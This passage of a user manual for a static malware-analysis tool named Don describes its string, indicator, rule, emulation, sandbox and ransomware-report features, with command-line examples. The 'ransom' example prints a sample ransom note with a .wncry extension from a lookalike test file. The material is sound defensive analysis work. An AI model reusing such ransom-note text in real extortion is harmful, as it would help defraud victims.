- **Functions** lists the functions Don found by following the code from the entry point (for the test program: 277 functions). The list shows address, name, size in bytes and instruction count. Use the filter box to narrow by name or address. An **Export all functions** button saves the list. Select a function to see the functions it calls and the functions that call it.
- **Pseudo-C** shows a simple C-like version of the selected function with `if` statements, loops and stack variables. It is built from machine code, so it helps you follow the flow but it is not the original source. A **Copy** button copies the text.
- **Interesting APIs** groups risky imported functions by capability: network, registry, files, processes, anti-debug, dynamic resolution, injection, crypto and more, with a one-line explanation of each. Under the notable list sits a **Common capability (low signal)** block for imports present in most modern executables; those also count at half weight in the capability score, and the summary card shows the notable count with a "+N common-capability imports" note underneath.
- **Crypto** looks for known algorithm constants: the AES S-box, SHA-256 round constants, CRC-32 tables, ChaCha/Salsa sigma constants, RC4 identity tables, and decode-loop key candidates from the disassembly. It also lists encoding tables and Windows crypto API imports. These are clues, because normal programs contain such tables too. They do not say a file encrypts your files, but they tell you where to look.
- **Hex** shows the raw bytes with jump buttons for the headers and each section.
- **Reverse engineering** is a bigger decompile of the whole program. The **Built-in** engine is Don's own x86/x64 disassembler and pseudo-C writer: it reads the file and never runs it, and its output is heuristic, not compilable C. You can instead point Don at an external **RetDec** install (a folder that contains `bin/` and `share/retdec/`). Set an output folder to save `<name>.c` there. The result is good for orientation only.

Disassembly (the actual machine instructions) is available from the command line with `disasm`, from the entry point or from any function name or address (`--func`).




## 8. The Data tab

The Data tab is about what the file contains. Tabs: **Search all, Strings, Network IOCs, Rules, Capa, Diff**.

- **Strings** lists the text found in the file, as ASCII and UTF-16, with offset, section and encoding. **Classified strings** groups them by kind: file paths, registry keys, mutex names, addresses, wallets, base64-looking blobs and more. Type in the **filter** box and the list narrows at once.

![The Strings page: each string with its offset and section, and the filter box above the list](docs/screenshots/strings.png)
- **Network IOCs** collects links, IP addresses, domains and e-mail addresses written in the file, including data placed after the last section. Entries are grouped (social / gaming services, other URLs, network imports, IPv4 addresses, domains, e-mails). It tells you who the file *could* talk to, not who it did. Hard-coded links that look like a service webhook are listed as hard-coded URLs with a warning; you recognize the shape yourself.
- **Rules** runs the built-in detection rules (a YARA-style engine) and shows the verdict, the rule names with weights (`+55 weight`), a short description of each, and the matched string ids. You can also choose your own `.yar` or `.rules` file.

![The Rules page: the verdict line with its weight, and each matched rule with its weight and what it means](docs/screenshots/rules.png)
- **Capa** runs the bundled Mandiant capa rule set (620 rules) over the file and lists what matched: the rule name, its namespace and scope, the description, and the MBC behaviours it maps to. The summary line says how many matched out of how many loaded and how many were skipped, a filter box narrows the list, and a folder button runs a different rule set. Static only: capa rules here are matched against parsed facts (sections, imports, strings, entry-point behaviour), and no code from the file runs.
- **Diff** compares two files. Choose the second file with the button; Don shows what changed in sections, imports, exports, indicators, toolchain and verdict (for example `normal (0) -> likely packed (16)` when comparing a program with its UPX-packed copy).
- **Search all** looks across the whole report at once, so you can find a word wherever it appears.

Press **Ctrl+K** at any time to jump to any tab by name.

The `carve` command (and the Embedded payloads card) finds a whole PE file hidden in an overlay, with its position, size and hash. ZIP archives with hidden file names are read in memory only, and a text file that actually holds PowerShell is flagged.




## 9. The Runtime tab

Runtime holds the optional extras. Tabs: **Sandbox, Dynamic, VM hand-off, Live, Memory**.

### 9.1 Sandbox (emulator)

The Sandbox is an **emulator**. Don interprets the instructions one by one inside the program, and the file itself is never run on your computer. Any files, registry or network the program seems to touch are fake: the emulator answers with made-up values (for example a fixed fake time). Press **Emulate** and you see how many instructions were stepped and which API calls were observed. It covers part of the code and stops with a clear message when it meets an instruction it does not support. For the test program the result looks like: *emulation stopped: unsupported instruction ... 30903 instructions executed, 122 API calls observed*, followed by an API trace. Emulation is a way to read behavior; it is never presented as execution.

### 9.1a Asking the emulator what happened (command line)

The window shows the result of a run. When a run stops somewhere you did not expect, the command line can show the run itself: the instructions it executed, the memory it wrote, and where a value came from.

`don FILE emulate --trace` prints the last 256 instructions before the stop, with registers and flags. `--trace-at <address>` prints the last executions of one address only. `--asm <address:count>` decodes instructions at the stop, which is the only way to read code the program wrote for itself. `--dump <address:length>` copies live memory at the stop.

Two of them answer "who changed this": `--watch-addr <address>` prints every write and read of one address with the step and the instruction, and `--watch-reg <name>` does the same for one register. With an address watched, the report also carries a provenance chain: for each write, the slot the value was read from, and for each register, the instruction that last set it. A value that is copied through ten places before it matters is then one run instead of ten. The write ring holds the last 8192 writes, so a chain longer than that is reported as truncated rather than guessed.

`emulate --json` writes the same run as data, and each field that has a limit says so in its own name. `transfers` lists the control transfers that crossed a section or entered memory the run had written, keeping the first 256 and the last 256 with `transfers_dropped` counting the middle. `watched` counts how often each watched address ran, with the step it first and last did; it covers the target of every transfer the recording rule accepted, including ones whose record fell out of the middle of `transfers`, so the two lists are not the same set. `data_refs` lists the image addresses the run read before it executed them, one entry per address with the step of that read, keeping the first 4,096 with `data_refs_dropped` counting the rest; the rule is the byte and not the page, so a table beside a decoder's code is recorded and an instruction fetch is not a data read. `data_refs_became_code` counts the addresses on that list, dropped ones included, that the run executed afterwards: a decoder that reads its own encoded bytes and then jumps into them is data first and code later, and the entry keeps the step of the read. On a sample that byte-scans its own image that counter, not the list, is the finding. `imports` is the table the image declares; `api_stubs` is every stub the run created, one entry per name it asked for, so a protected sample shows a handful of imports and hundreds of stubs because its own loader resolves by name rather than through the table (the PECompact cmd sample: 4 and 984, all 984 names distinct). `oep_own_section` and `handoff_return` are independent checks and can disagree: the first is a write-then-execute target inside the entry's own section, the second a written byte anywhere in the image executed after the oep step, so equal values on one sample are that sample's shape and not one field derived from the other. `code_at` keeps the bytes at each address a reader needs, because the live image is gone once the run ends. The two rings keep the newest end of the run: `write_log` holds the last 200,000 writes with `write_log_dropped` counting the ones that fell out, and `exec_ring` the last 200,000 executed steps with `exec_ring_dropped` doing the same. The step ring is only kept and exported when the step trace is on (`--trace` or `--trace-at`), because 200,000 pairs is several megabytes; without it `exec_ring` is `null` rather than empty, so "no history kept" and "history kept and empty" stay apart. `write_log_capped` means at least one write was dropped - not that the ring is full - so a ring that filled exactly and dropped nothing reads as not capped. `exec_growth` samples coverage every million steps. A field the run did not measure is `null`, and a field it measured and found nothing in is `[]`; the two are never the same value.

`--trace-copy` adds a line for every string copy the emulator performs. It is off by default, because one run can print half a million lines and take three times as long.

A stop caused by the step limit now says whether it was progress or a loop. The run samples its own coverage every million steps, so the message reads either *coverage stopped growing ... no new instruction address in that window* or *coverage was still growing ... K new instruction addresses in the last N steps*. The same report carries the stack pointer range and whether it ever left the thread stack, which settles in one run whether a program switched stacks or stayed on the thread's own.

### 9.2 Dynamic

Dynamic sends a file to a **CAPE sandbox server that you host yourself**. You enter its address in Settings. Upload happens only after you confirm, in the GUI or with `--yes` on the command line. Don itself never runs the file.

What comes back is shown in the tab and in the HTML, Markdown and JSON exports:

- **The verdict and the score** the sandbox gave, its signatures, and the process list.
- **A parent/child process tree**: every process carries its parent id, so an injection chain reads as a chain (`explorer.exe (1234)` then `\_ rundll32.exe (4321)`) instead of a flat list.
- **What it touched**, in separate groups: registry keys read, written and deleted, file paths read, written and deleted, and DNS lookups. Flat lists from older server versions are still read, so nothing is lost when the report layout differs.
- **Screenshots** of the sandbox desktop, fetched from the server for that task and shown in the tab as images (PNG, up to four, scaled to the window). A file that is not a PNG is skipped instead of breaking the view.

**Resuming without uploading again.** A long analysis can outlast the wait. When a wait times out, the message names the task id, and `don FILE dynamic --task <id>` collects that task's report without uploading anything (no `--yes` needed, because nothing leaves the machine). The Dynamic tab has the same field and button ("collect a task already submitted"). This matters on a slow line: the sample is not sent twice.

**The server address and token** live in the config file, which is written `0600` on unix, so other accounts on the machine cannot read the token.

This feature needs your own server and was not tested against a real CAPE server, so the tab stops at its setup screen. Uploads are plain `http` to your server, with no TLS, so keep it on a network you trust.

### 9.3 VM hand-off

VM hand-off prepares a package (a checklist and a SHA-256 manifest) for an **isolated, offline virtual machine that you control**, and asks you to confirm each point first. Don never touches a virtual machine. The command line requires `--i-have-an-isolated-offline-vm` every time.

### 9.4 Live

Live lists the network connections of processes already running on **your own** computer (process id, protocol, local and remote address, state). It does not run the file.

### 9.5 Memory

Memory reads regions of a running process that you choose. It may need special permissions, and the screen shows the layout only.




## 10. Settings and VirusTotal

### 10.1 Settings

- **Theme**: dark or light. You can also start with the `DON_THEME=light` variable.
- **External tools** (all optional, because Don decodes UPX natively and has a signature database built in): the official `upx` tool as a fallback for odd UPX variants, **Detect It Easy** (`diec`) to cross-check Compiler and Packers, each with a path field and a Browse button, and an indicator `not found` or the detected path. Don never executes the analyzed file with these tools.
- **AI summary (optional)**: choose a provider (**OpenRouter, OpenAI-compatible, Anthropic, Gemini**), type the exact model id (used as written), and paste your own API key. The key field is masked. Keys are stored as plain text next to the config file, are never synced and never exported. The finished static-analysis *report text* is sent to the provider you choose; the file itself is never sent. A button summarizes the open file.
- **CAPE server** settings for the Dynamic feature.

### 10.2 VirusTotal

The VirusTotal tab looks a file up by its **SHA-256 hash**. By default it only sends the hash. You enter your own API key (a free key works but allows only a few requests per minute). An option adds related domains, IP addresses and dropped files. **Uploading the file is a separate button** with a clear warning: anything uploaded becomes available to analysts, security vendors and paying customers and cannot be taken back. Only upload files you own and are sure about.

## 11. The Views tab: thirteen focused reports

Each view is a single command. Press the view name, set its small options if it has any, press **run**, read the output, then **Save** it to a file or **copy** it. Every view also has an **advanced arguments** field that is passed to `don` as written. The window runs exactly the same engine as the terminal, so a view and the matching command print identical output.

### 11.1 `graph`

Prints the basic blocks and the control flow of each function, as plain text or as a Graphviz DOT file you can paste into Graphviz.

Terminal equivalent: `don FILE graph`

Real output on the harmless test program:

```text
$ don t64.exe graph
function entry_point @ 0x14000427c
  loc_14000427c (4 insns) -> [loc_140004104]
  loc_140004104 (6 insns) -> [loc_140004120, loc_14000411c]
  loc_14000411c (2 insns) -> [loc_140004158]
  loc_140004120 (5 insns) -> [loc_14000411c, loc_140004139]
  loc_140004139 (3 insns) -> [loc_14000411c, loc_140004144]
  loc_140004144 (3 insns) -> [loc_140004158, loc_14000414f]
  loc_14000414f (2 insns) -> [loc_140004158]
  loc_140004158 (4 insns) -> [loc_140004187, loc_140004165]
  loc_140004165 (2 insns) -> [loc_140004173, loc_14000416e]
  loc_14000416e (1 insns) -> [loc_140004173]
  loc_140004173 (4 insns) -> [loc_140004187]
  loc_140004187 (3 insns) -> [loc_1400041b2, loc_140004190]
  loc_140004190 (2 insns) -> [loc_14000419e, loc_140004199]
```

### 11.2 `callgraph`

Shows which function calls which for the whole file: the number of functions and call edges, and the most-called functions.

Terminal equivalent: `don FILE callgraph`

Real output on the harmless test program:

```text
$ don t64.exe callgraph
217 functions, 769 call edges
most-called functions:
     72x  sub_140004a5c
     52x  sub_140003120
     31x  sub_140002208
     30x  sub_140007808
     21x  sub_140007908
     20x  sub_14000228c
     15x  sub_140002ec4
     14x  sub_140002000
     14x  sub_14000727c
     13x  sub_140004a7c
     13x  sub_140007ea0
     11x  sub_140002740
```

### 11.3 `switches`

Finds jump tables, where the code picks one of many targets. Says so when none are found.

Terminal equivalent: `don FILE switches`

Real output on the harmless test program:

```text
$ don t64.exe switches
no jump tables found (direct switch lowering, or tables not referenced via rip-relative reads)

```

### 11.4 `deadcode`

Lists executable bytes that no discovered function covers (regions of at least 24 bytes that are not padding): possible dead code, or code reached only indirectly.

Terminal equivalent: `don FILE deadcode`

Real output on the harmless test program:

```text
$ don t64.exe deadcode
executable bytes: 61440 total, 60127 covered by discovered functions (2.1% uncovered)
4 uncovered region(s) (>= 24 bytes, not padding):
  0x00001fe2-0x00002000       30 bytes  [.text]  no discovered function covers this range (dead code, or reached only indirectly)
  0x00004ae2-0x00004b00       30 bytes  [.text]  no discovered function covers this range (dead code, or reached only indirectly)
  0x0000cdf8-0x0000ce10       24 bytes  [.text]  no discovered function covers this range (dead code, or reached only indirectly)
  0x0000ced7-0x0000cef0       25 bytes  [.text]  no discovered function covers this range (dead code, or reached only indirectly)

```

### 11.5 `timeline`

The build story: compile timestamp (forgeable), Rich header toolchain, manifest, signature state and overlay.

Terminal equivalent: `don FILE timeline`

Real output on the harmless test program:

```text
$ don t64.exe timeline
Build story:

  compile timestamp      2022-08-06 06:41:05 UTC (forgeable - packers wipe or fake it)
  Rich header toolchain  unknown/unused build 0 x0, tool id 0x98 build 20115 x1, tool id 0xab build 40219 x33, tool id 0xaa build 40219 x118, tool id 0x9e build 40219 x9, tool id 0x93 build 30729 x5, 
  manifest               requestedExecutionLevel=asInvoker
  signature              no certificate table - NOT signed (or signature stripped)

```

### 11.6 `xrefs`

References between code and data: total count, the most-referenced targets, and an optional target address to filter on.

Terminal equivalent: `don FILE xrefs`

Real output on the harmless test program:

```text
$ don t64.exe xrefs
4619 xrefs total (use --to <addr> to filter, --json for all)
most-referenced targets:
    162x  0x140002208  sub_140002208
    160x  0x140004a5c  sub_140004a5c
     61x  0x140003120  sub_140003120
     44x  0x140010138  KERNEL32.dll!DecodePointer
     40x  0x140007808  sub_140007808
     33x  0x140004a7c  sub_140004a7c
     30x  0x140002ec4  sub_140002ec4
     27x  0x14000931f  sub_14000931f
     27x  0x14000ea31  sub_14000ea31
     26x  0x140001074  sub_140001074
     25x  0x140007908  sub_140007908
     23x  0x140010088  KERNEL32.dll!GetLastError
```

### 11.7 `xstrings`

Looks for text hidden with a single-byte XOR key by trying every key. Says so when no encrypted string regions are found.

Terminal equivalent: `don FILE xstrings`

Real output on the harmless test program:

```text
$ don t64.exe xstrings
no single-byte-XOR encrypted string regions found

```

### 11.8 `similar`

Compares the open file to a second file with a fuzzy (ssdeep-style) hash and prints a similarity score out of 100.

Terminal equivalent: `don FILE similar`

Real output on the harmless test program:

```text
$ don t64.exe similar t64-upx.exe
ssdeep  t64.exe  3072:j8wDSRUT0kbAYn2GgYleYN2fHYTo+N:j8DRUTBbAMpgYUgT9
ssdeep  t64-upx.exe  1536:7bzt2TrMPJNwiUbbDt/w1jwQEQ/+cK2fHYT0yM:7bpArggiUbC1jDB/ZfHYT0yM
similarity: 71/100  (likely same family)

```

### 11.9 `profile`

A heuristic guess of behavior and likely family from markers inside the file: what it looks like, family or tool markers, what it does, how it encrypts, where it writes.

Terminal equivalent: `don FILE profile`

Real output on the harmless test program:

```text
$ don t64.exe profile
Behavior and family guess (HEURISTIC - static evidence, a lead not a verdict)

Looks like:
  * ordinary program: no malicious pattern matched [low confidence]
      - no combination of imports/strings matched a known behavior class (a miss is not proof of safety)

Family / tool markers:
  none found (no known family marker strings)

What it does:
  nothing found

How it encrypts:
  - RC4 (identity table) constants present in the file (0..255 identity table: RC4 state initialisation (also used by other code, treat as a hint))
```

### 11.10 `ransom`

Builds a ransomware report: the extension it would add, the ransom note text, the crypto scheme and the recovery sabotage it contains. A clean file prints that no ransomware signals were found, which is not proof of safety.

Terminal equivalent: `don FILE ransom`

Real output on the harmless test program:

```text
$ don lookalike-locker.exe ransom
Ransomware variant report (HEURISTIC - static evidence, not a verdict)

Variant: AES only (symmetric; key held or derived on the machine), appends .wncry, drops a ransom note, sabotages recovery

Appended extension(s):
  - .wncry
      evidence: string: .wncry

Ransom note:
  - ransom note text
      evidence: string: your files have been encrypted. send 0.05 btc to 1preparedteachingaddressonly to get them back.

Crypto scheme:
  - AES only (symmetric; key held or derived on the machine)
```

### 11.11 `known-good`

Helps with false alarms: mark this exact file (by SHA-256) as known good, list the marked files, or remove a mark. Findings stay visible; Don only changes how the verdict is shown.

Terminal equivalent: `don FILE known-good`

### 11.12 `batch`

Analyzes every PE file in a folder and writes an HTML table with one row per file.

Terminal equivalent: `don FILE batch` (needs a folder or artifacts folder)

### 11.13 `vm-correlate`

If you ran a file in your own isolated VM, export results from tools such as Process Monitor, Regshot or dropped files, choose that folder, and Don links them to the static analysis. It only reads those files.

Terminal equivalent: `don FILE vm-correlate` (needs a folder or artifacts folder)



## 12. Triage, exports and shortcuts

- **Triage** (button in the top bar) opens a floating panel with a one-screen verdict: file type, true type (from content, not the name), size, MD5 and SHA-256, compiler, structure score, rules verdict, signature state, build time, entry point, version info, imports, indicators and the top reasons, with recommended next steps. The panel has **Copy**, **Save**, **explain**, **Save JSON** and **Save Markdown** buttons and a line filter. Close it with its X button.
- **Export report** writes a self-contained report (HTML and/or Markdown). The **Export…** menu beside it holds **Case folder** (IOC json, STIX, YARA, report and summary; the sample is not copied), **YARA rule**, **STIX 2.1 bundle**, **IOC JSON**, and **Recovered source** (that entry only appears when the file has recoverable source). **Folder** opens a folder, **Recent** lists recent files.
- **Ctrl+K** jumps to any tab by name.

## 13. The CLI tab

The CLI tab lists every command line option as a copy-and-paste list, grouped (Basics, Structure, and so on). Press **copy** next to a command, then paste it into a terminal; the open file is filled in as the path. It is a quick way to learn the command line from inside the window.

## 14. Command line reference

Pattern: `don FILE COMMAND [OPTIONS]`. A folder can be given instead of a file for `triage` and `batch`. Without a command, `info` runs.

**Options shared by most commands:**

| Option | Meaning |
|---|---|
| `--json` | Print JSON instead of text |
| `--mode <static\|dynamic\|both>` | Analysis mode. `dynamic` and `both` upload the file to **your own** CAPE server and need `--yes`. Applies to `report` and `dynamic`. Don itself never runs the file |
| `--yes` | Confirm that the sample may be uploaded to the configured CAPE server |
| `--csv` | With a folder and `triage`: CSV output |
| `-h, --help` | Print help |

Each command below shows its description, its own options and a real example from the harmless test files (long output is cut). The complete, verbatim help of every command is in Appendix A.



### 14.1 Looking inside a PE file

#### `info`

Everything except disassembly/pseudo-C (default).

Usage: `don <FILE> info [OPTIONS]`

Example:

```text
$ don t64.exe info
=== HEADERS ===
Machine        : x86-64 (AMD64)
Bits           : 64
Type           : EXE/other
Subsystem      : Windows Console
Timestamp      : 2022-08-06 06:41:05 UTC (1659768065)  (can be forged / zeroed by the build)
Sections       : 6
Entry point RVA: 0x427c
Image base     : 0x140000000
Size of image  : 0x21000
Checksum       : 0x2a492
Linker version : 10.0
File flags     : EXECUTABLE_IMAGE, LARGE_ADDRESS_AWARE
DLL flags      : DYNAMIC_BASE (ASLR), NX_COMPAT (DEP), TERMINAL_SERVER_AWARE
File size      : 108032 bytes, entropy 6.087

=== HASHES ===
MD5    : cbebaecdbfaa5b810f3073e56c5daa03
SHA256 : 6d84e9a0cd6255e91e8cd413f03b84376d2d6e3ad98128443d33bd76b03d5a1a
imphash: c51d659b4b1142d4af3795d09f1d63f7

=== COMPILER / LANGUAGE ===
MSVC / Visual Studio (C or C++) [high confidence]
    - Rich header present (written by Microsoft link.exe): unknown/unused build 0 x0; tool id 0x98 build 20115 x1; tool id 0xab build 40219 x33; tool id 0xaa build 40219 x118; tool id 0x9e build 40219
    - linker version 10.0 => MSVC / Visual Studio 2010 (linker 10.x)
    - string: "Microsoft Visual C++ Runtime Library"

Rich header entries (Microsoft tool usage per object file):
  unknown/unused                   build 0       used 0 times
  tool id 0x98                     build 20115   used 1 times
  tool id 0xab                     build 40219   used 33 times
  tool id 0xaa                     build 40219   used 118 times
  tool id 0x9e                     build 40219   used 9 times
  tool id 0x93                     build 30729   used 5 times
  import0 (imports)                build 0       used 95 times
  tool id 0xae                     build 40219   used 1 times
  tool id 0x9a                     build 40219   used 1 times
  tool id 0x9d                     build 40219   used 1 times
=== SECTIONS ===
name            vaddr      vsize    raw_off   raw_size flag entropy
.text          0x1000     0xee21      0x400     0xf000 R-X    6.387
.rdata        0x10000     0x3844     0xf400     0x3a00 R--    4.844
.data         0x14000     0x4144    0x12e00     0x1400 RW-    1.981
.pdata        0x19000      0xb40    0x14200      0xc00 R--    4.618
.rsrc         0x1a000     0x53f4    0x14e00     0x5400 R--    5.484
... (175 more lines)
```

#### `headers`

File header, optional header, flags.

Usage: `don <FILE> headers [OPTIONS]`

Example:

```text
$ don t64.exe headers
Machine        : x86-64 (AMD64)
Bits           : 64
Type           : EXE/other
Subsystem      : Windows Console
Timestamp      : 2022-08-06 06:41:05 UTC (1659768065)  (can be forged / zeroed by the build)
Sections       : 6
Entry point RVA: 0x427c
Image base     : 0x140000000
Size of image  : 0x21000
Checksum       : 0x2a492
Linker version : 10.0
File flags     : EXECUTABLE_IMAGE, LARGE_ADDRESS_AWARE
DLL flags      : DYNAMIC_BASE (ASLR), NX_COMPAT (DEP), TERMINAL_SERVER_AWARE
File size      : 108032 bytes, entropy 6.087

```

#### `sections`

Sections with entropy and flags.

Usage: `don <FILE> sections [OPTIONS]`

Example:

```text
$ don t64.exe sections
name            vaddr      vsize    raw_off   raw_size flag entropy
.text          0x1000     0xee21      0x400     0xf000 R-X    6.387
.rdata        0x10000     0x3844     0xf400     0x3a00 R--    4.844
.data         0x14000     0x4144    0x12e00     0x1400 RW-    1.981
.pdata        0x19000      0xb40    0x14200      0xc00 R--    4.618
.rsrc         0x1a000     0x53f4    0x14e00     0x5400 R--    5.484
.reloc        0x20000      0x354    0x1a200      0x400 R--    2.549

```

#### `imports`

Imported functions grouped by DLL (includes delay-load imports).

Usage: `don <FILE> imports [OPTIONS]`

Example:

```text
$ don t64.exe imports

KERNEL32.dll
    ExitProcess
    GetCommandLineW
    SearchPathW
    SetInformationJobObject
    CreateProcessW
    SetHandleInformation
    WaitForSingleObjectEx
    AssignProcessToJobObject
    FormatMessageW
    GetExitCodeProcess
    GetModuleFileNameW
    QueryInformationJobObject
    MultiByteToWideChar
    GetStartupInfoW
    GetTempPathW
    CreateJobObjectA
    GetStdHandle
    GetLastError
    SetStdHandle
    GetFileType
    SetConsoleCtrlHandler
    SetCurrentDirectoryW
    CloseHandle
    HeapSize
    GetProcessHeap
    SetEndOfFile
    SetEnvironmentVariableW
    HeapFree
    HeapAlloc
    EnterCriticalSection
    LeaveCriticalSection
    GetStringTypeW
    UnhandledExceptionFilter
    SetUnhandledExceptionFilter
    IsDebuggerPresent
    RtlVirtualUnwind
    RtlLookupFunctionEntry
    RtlCaptureContext
    EncodePointer
    DecodePointer
    TerminateProcess
    GetCurrentProcess
    InitializeCriticalSectionAndSpinCount
... (48 more lines)
```

#### `exports`

Exported functions.

Usage: `don <FILE> exports [OPTIONS]`

Example:

```text
$ don t-dll-exports.dll exports
(0 exports)

```

#### `pdb`

PDB path / GUID / age from the debug directory.

Usage: `don <FILE> pdb [OPTIONS]`

Example:

```text
$ don t64.exe pdb
PDB path: C:\Users\user1\Projects\simple_launcher\dist\t64.pdb
GUID    : BD2B7C95-C8DD-4547-99F6-0DBBFEDF5A30
Age     : 1

```

#### `resources`

Resources: tree, version info, manifest.

Usage: `don <FILE> resources [OPTIONS]`

Example:

```text
$ don t64.exe resources
Resource tree (10 entries):
  GROUP_ICON     1 entries, 104 bytes total
  ICON           7 entries, 19672 bytes total
  MANIFEST       1 entries, 346 bytes total
  VERSION        1 entries, 776 bytes total

Version info:
  File version   : 1.1.0.14
  Product version: 1.1.0.14
  CompanyName     : Simple Launcher User
  FileDescription : Simple Launcher Executable
  FileVersion     : 1.1.0.14
  InternalName    : t64.exe
  LegalCopyright  : Copyright (C) Simple Launcher User
  OriginalFilename: t64.exe
  ProductName     : Simple Launcher
  ProductVersion  : 1.1.0.14

Manifest:
<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">
  <trustInfo xmlns="urn:schemas-microsoft-com:asm.v3">
    <security>
      <requestedPrivileges>
        <requestedExecutionLevel level="asInvoker" uiAccess="false"></requestedExecutionLevel>
      </requestedPrivileges>
    </security>
  </trustInfo>
</assembly>

```

#### `tls`

TLS callbacks (code that runs BEFORE the entry point).

Usage: `don <FILE> tls [OPTIONS]`

Example:

```text
$ don t64.exe tls
No TLS directory.

```

#### `relocs`

Base relocation table summary.

Usage: `don <FILE> relocs [OPTIONS]`

Example:

```text
$ don t64.exe relocs
4 relocation blocks, 164 entries:
  DIR64 (64-bit)     164
  page 0x10000: 8 fixups (0x102d8 0x102e0 0x102e8 0x102f0 0x10308 0x10310 ...)
  page 0x11000: 22 fixups (0x110c8 0x110d8 0x110e8 0x110f8 0x11108 0x11118 ...)
  page 0x14000: 101 fixups (0x14000 0x14010 0x14980 0x14a90 0x14a98 0x14aa0 ...)
  page 0x15000: 33 fixups (0x15270 0x15278 0x15280 0x15288 0x15290 0x15298 ...)

```

#### `cert`

Authenticode certificates + signed-digest check (chain/RSA signature/timestamp NOT verified).

Usage: `don <FILE> cert [OPTIONS]`

Example:

```text
$ don t64.exe cert
No certificate table: the file is NOT signed (or the signature was stripped).

```

#### `loadconfig`

Load Config directory: security cookie, SEH table, Control Flow Guard flags.

Usage: `don <FILE> loadconfig [OPTIONS]`

Example:

```text
$ don t64.exe loadconfig
no load config directory

```

#### `exceptions`

Exception directory (.pdata RUNTIME_FUNCTION entries, x64).

Usage: `don <FILE> exceptions [OPTIONS]`

Example:

```text
$ don t64.exe exceptions
240 RUNTIME_FUNCTION entries (.pdata):
  0x00001000 - 0x00001072  unwind 0x00012e20
  0x00001074 - 0x000010e6  unwind 0x00012e10
  0x000010e8 - 0x0000114f  unwind 0x00012cb8
  0x00001150 - 0x00001391  unwind 0x00012e40
  0x00001394 - 0x0000147d  unwind 0x00012e30
  0x00001480 - 0x000014c9  unwind 0x00012edc
  0x000014cc - 0x0000150d  unwind 0x00012880
  0x00001514 - 0x00001562  unwind 0x000124a8
  0x00001564 - 0x00001728  unwind 0x00012e74
  0x00001728 - 0x00001a4f  unwind 0x00012e90
  0x00001a50 - 0x00001c5c  unwind 0x00012e5c
  0x00001c5c - 0x00001fd8  unwind 0x00012eb4
  0x00001fd8 - 0x00001fe2  unwind 0x00012edc
  0x00002000 - 0x0000201f  unwind 0x00012350
  0x00002020 - 0x000020fd  unwind 0x00012354
  0x00002100 - 0x00002153  unwind 0x00012880
  0x00002174 - 0x00002205  unwind 0x00012390
  0x00002208 - 0x00002245  unwind 0x00012480
  0x00002248 - 0x00002289  unwind 0x00012880
  0x0000228c - 0x0000232d  unwind 0x00012880
  0x00002330 - 0x00002446  unwind 0x000123b4
  0x00002448 - 0x000024e0  unwind 0x00012edc
  0x000024e0 - 0x00002596  unwind 0x00012cb8
  0x000025a0 - 0x00002680  unwind 0x00012880
  0x00002680 - 0x000026a7  unwind 0x00012edc
  0x000026a8 - 0x0000270b  unwind 0x00012880
  0x0000270c - 0x0000273d  unwind 0x00012880
  0x000027c8 - 0x000029b3  unwind 0x000123cc
  0x000029b4 - 0x000029ff  unwind 0x000123f4
  0x00002a08 - 0x00002a2a  unwind 0x00012400
  0x00002a2c - 0x00002c63  unwind 0x00012408
  0x00002c64 - 0x00002d0b  unwind 0x00012420
  0x00002d0c - 0x00002d29  unwind 0x00012450
  0x00002d2c - 0x00002e5a  unwind 0x00012458
  0x00002e5c - 0x00002ec2  unwind 0x00012480
  0x00002ec4 - 0x00002eea  unwind 0x00012edc
  0x00002ef4 - 0x0000303f  unwind 0x00012488
  0x00003040 - 0x0000307b  unwind 0x000124a8
  0x0000307c - 0x000030ad  unwind 0x00012edc
  0x000030b0 - 0x0000311f  unwind 0x00012abc
  0x00003120 - 0x0000313e  unwind 0x00012450
  0x00003140 - 0x000031ff  unwind 0x00012edc
  0x00003200 - 0x000033b6  unwind 0x00012e74
  0x000033b8 - 0x00003410  unwind 0x000124b4
... (58 more lines)
```

#### `hashes`

MD5, SHA-256 and imphash.

Usage: `don <FILE> hashes [OPTIONS]`

Example:

```text
$ don t64.exe hashes
MD5    : cbebaecdbfaa5b810f3073e56c5daa03
SHA256 : 6d84e9a0cd6255e91e8cd413f03b84376d2d6e3ad98128443d33bd76b03d5a1a
imphash: c51d659b4b1142d4af3795d09f1d63f7
section hashes (SHA-256 of raw bytes):
  .text     69b174a4e78d587b166b8f2295ba42c8d36eec2cb3407a40029c98f6e1881500
  .rdata    b65693d341534755f0633cd6b7903d879bf24381fb680bf331360daed9e69d54
  .data     47f5b0524d633ee38cc3f1e7bef09c8a4bdc5bc928539102c83f65862a2d591f
  .pdata    528cadd57d17614dcb423dc731d0e1d4fd1e9563991fea46f2f86eadd41bd9cd
  .rsrc     92e2b5970f3b3f2a20e61510a7065ac58d378cc6b6e557fcdf1fa081bd8ad1eb
  .reloc    9375045f6fe8c49641ad47f73fde31395d70a9cef539f05d4765f306e5f2831c

```

#### `compiler`

Which language / compiler built this file (with evidence).

Usage: `don <FILE> compiler [OPTIONS]`

Example:

```text
$ don t64.exe compiler
MSVC / Visual Studio (C or C++) [high confidence]
    - Rich header present (written by Microsoft link.exe): unknown/unused build 0 x0; tool id 0x98 build 20115 x1; tool id 0xab build 40219 x33; tool id 0xaa build 40219 x118; tool id 0x9e build 40219
    - linker version 10.0 => MSVC / Visual Studio 2010 (linker 10.x)
    - string: "Microsoft Visual C++ Runtime Library"

Rich header entries (Microsoft tool usage per object file):
  unknown/unused                   build 0       used 0 times
  tool id 0x98                     build 20115   used 1 times
  tool id 0xab                     build 40219   used 33 times
  tool id 0xaa                     build 40219   used 118 times
  tool id 0x9e                     build 40219   used 9 times
  tool id 0x93                     build 30729   used 5 times
  import0 (imports)                build 0       used 95 times
  tool id 0xae                     build 40219   used 1 times
  tool id 0x9a                     build 40219   used 1 times
  tool id 0x9d                     build 40219   used 1 times
diec: not found (set its path in the GUI Settings tab, set DON_DIEC, or install Detect It Easy)

```

#### `packed`

Packed/encrypted heuristics with reasons.

Usage: `don <FILE> packed [OPTIONS]`

Example:

```text
$ don t64-upx.exe packed
Verdict: likely packed (score 16)
  +3: section 'UPX0' is typical of UPX
  +2: section 'UPX0' is empty on disk but 98304 bytes in memory (unpacks at runtime)
  +2: section 'UPX0' is writable AND executable
  +3: section 'UPX1' is typical of UPX
  +2: section 'UPX1' has very high entropy 7.90 (compressed/encrypted data)
  +2: section 'UPX1' is writable AND executable
  +2: only 5 imports and they include LoadLibrary+GetProcAddress (imports resolved at runtime)

```

#### `diedb`

